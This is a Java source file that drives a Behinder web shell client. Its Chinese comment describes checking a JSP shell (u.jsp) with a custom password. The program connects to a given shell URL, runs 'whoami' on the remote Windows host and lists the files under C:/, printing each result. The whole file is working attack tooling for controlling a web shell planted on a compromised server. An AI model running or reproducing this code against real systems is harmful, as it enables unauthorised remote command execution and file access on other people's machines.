import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

/** 参数化：url / password / protocolId，验证 u.jsp + c6e_cls + 自定义密码 */
public class WireJsp6 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", a[0]);
        sh.put("type", "jsp");
        sh.put("password", a[1]);
        sh.put("transProtocolId", Integer.parseInt(a[2]));
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        try {
            System.out.println("[1] doConnect = " + svc.doConnect());
        } catch (Throwable t) {
            System.out.println("[1] doConnect ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
        try {
            JSONObject r = svc.runCmd("whoami", "C:/");
            System.out.println("[2] runCmd whoami: status=" + r.optString("status")
                    + " msg=[" + r.optString("msg").trim().replace("\r", "") + "]");
        } catch (Throwable t) {
            System.out.println("[2] runCmd ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
        try {
            JSONObject r = svc.listFiles("C:/");
            System.out.println("[3] listFiles bytes=" + r.toString().length());
        } catch (Throwable t) {
            System.out.println("[3] listFiles ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
    }
}
